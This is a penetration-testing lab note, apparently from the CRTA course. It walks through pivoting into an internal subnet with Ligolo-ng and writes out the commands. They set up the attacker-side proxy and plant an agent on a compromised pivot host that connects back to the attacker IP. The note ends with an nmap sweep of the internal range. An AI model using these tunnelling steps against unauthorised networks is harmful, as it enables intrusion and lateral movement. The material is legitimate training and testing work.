# Pivoting with Ligolo-ng (CRTA)

## Why Ligolo-ng?
- 192.168.98.0/24 is not reachable from attacker (VPN) network
- Better & faster than Proxychains + SSH -D
- Creates a real TUN interface → native tools work (nmap, crackmapexec, etc.) without proxychains

## Network Context
```
Attacker (Parrot)  →  10.10.200.58
Pivot (privilege)  →  192.168.80.10
Internal range     →  192.168.98.0/24
```

---

## 1. Setup on Attacker (Parrot)

### Download
```sh
wget https://github.com/nicocha30/ligolo-ng/releases/download/v0.4.3/ligolo-ng_proxy_0.4.3_Linux_64bit.tar.gz
wget https://github.com/nicocha30/ligolo-ng/releases/download/v0.4.3/ligolo-ng_agent_0.4.3_Linux_64bit.tar.gz

tar -xzf ligolo-ng_proxy_0.4.3_Linux_64bit.tar.gz
tar -xzf ligolo-ng_agent_0.4.3_Linux_64bit.tar.gz
```

### Create TUN interface
```sh
sudo ip tuntap add user ff02x9e mode tun ligolo
sudo ip link set ligolo up
```

### Fix routing
```sh
sudo ip route del 192.168.98.0/24 dev tun0 2>/dev/null
sudo ip route add 192.168.98.0/24 dev ligolo
```

### Start Proxy
```sh
sudo ./proxy -selfcert -laddr 0.0.0.0:443
```

---

## 2. Setup on Pivot (192.168.80.10)

```sh
# Transfer agent
scp agent privilege@192.168.80.10:/tmp/

# On pivot
cd /tmp
chmod +x agent
./agent -connect 10.10.200.58:443 -ignore-cert
```

---

## 3. Activate Tunnel (Proxy side)

```sh
ligolo-ng » session
# Select session 1

[Agent : privilege@ubuntu-virtual-machine] » start
```

Tunnel is now active.

---

## 4. Verification

```sh
ip route | grep 192.168.98
# Should show: 192.168.98.0/24 dev ligolo scope link   (no linkdown)

ping -c 2 192.168.98.2
nmap -sn 192.168.98.0/24
```

**Live hosts found:**
- 192.168.98.2
- 192.168.98.15
- 192.168.98.30
- 192.168.98.120

---

## Quick Commands Cheatsheet

| Action                    | Command                                      |
|--------------------------|----------------------------------------------|
| Create interface         | `sudo ip tuntap add user $(whoami) mode tun ligolo` |
| Bring interface up       | `sudo ip link set ligolo up`                 |
| Add route                | `sudo ip route add 192.168.98.0/24 dev ligolo` |
| Start proxy              | `sudo ./proxy -selfcert -laddr 0.0.0.0:443`  |
| Start agent (pivot)      | `./agent -connect <ATTACKER_IP>:443 -ignore-cert` |
| Select session + start   | `session` → `1` → `start`                    |

---

## Notes
- Keep both proxy and agent running
- No proxychains needed after tunnel is up
- Use normal nmap, cme, psexec, etc. directly against 192.168.98.x
```
